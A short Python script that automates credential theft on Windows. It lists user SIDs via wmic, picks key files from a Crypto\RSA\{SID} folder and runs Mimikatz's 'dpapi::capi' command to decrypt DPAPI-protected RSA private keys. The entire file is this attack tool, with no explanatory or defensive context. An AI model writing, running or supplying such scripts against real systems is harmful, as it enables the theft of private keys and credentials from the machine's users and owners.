import os
import glob
import subprocess
import ctypes

# Check if the script is running as administrator (Windows)
def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin() != 0
    except:
        return False

# Get all user SIDs from the system
def get_all_user_sids():
    sids = subprocess.check_output('wmic useraccount get sid', shell=True)
    sids_list = sids.decode().strip().split("\n")[1:]  # Skip the header line
    return [sid.strip() for sid in sids_list if sid.strip()]

# Get the list of files in the 'Crypto\RSA\{sid}' folder in the current directory
def get_sid_folder_files(sid):
    # Assuming 'Crypto\RSA' is in the current directory, adjust the path if needed
    sid_folder_path = os.path.join(os.getcwd(), "Crypto", "RSA", sid)
    files = glob.glob(sid_folder_path + "/*")  # Get all files in the folder
    return files

# Run Mimikatz with the given command
def run_mimikatz(command):
    print(f"Running command: {' '.join(command)}")  # Debugging
    subprocess.run(command, shell=True)

# Ensure the script is running with administrator privileges
if not is_admin():
    print("This script requires administrator privileges. Please run as administrator.")
else:
    # Get all available SIDs
    user_sids = get_all_user_sids()
    if not user_sids:
        print("No user SIDs found.")
    else:
        print("Available SIDs:")
        for idx, sid in enumerate(user_sids, 1):
            print(f"{idx}. {sid}")

        # Ask the user to select which SID to use
        try:
            sid_choice = int(input(f"Please select the SID to use (1-{len(user_sids)}): "))
            if 1 <= sid_choice <= len(user_sids):
                selected_sid = user_sids[sid_choice - 1]
                print(f"Selected SID: {selected_sid}")

                # Get the list of files in the selected SID's folder under Crypto\RSA
                files = get_sid_folder_files(selected_sid)
                if files:
                    # Pick the first file (assuming only one relevant file)
                    selected_file = files[0]  # You can modify this to select a specific file based on criteria
                    print(f"Selected file: {selected_file}")

                    # Build the dpapi::capi command (provide full path to file)
                    dpapi_command = f"dpapi::capi /in:\"{selected_file}\""
                    print(f"Running DPAPI command: {dpapi_command}")  # Debugging
                    
                    # Run the dpapi::capi command with Mimikatz
                    run_mimikatz([ "mimikatz.exe", dpapi_command ])
                else:
                    print("No files found in the SID folder.")
            else:
                print("Invalid SID choice.")
        except ValueError:
            print("Invalid input. Please enter a number.")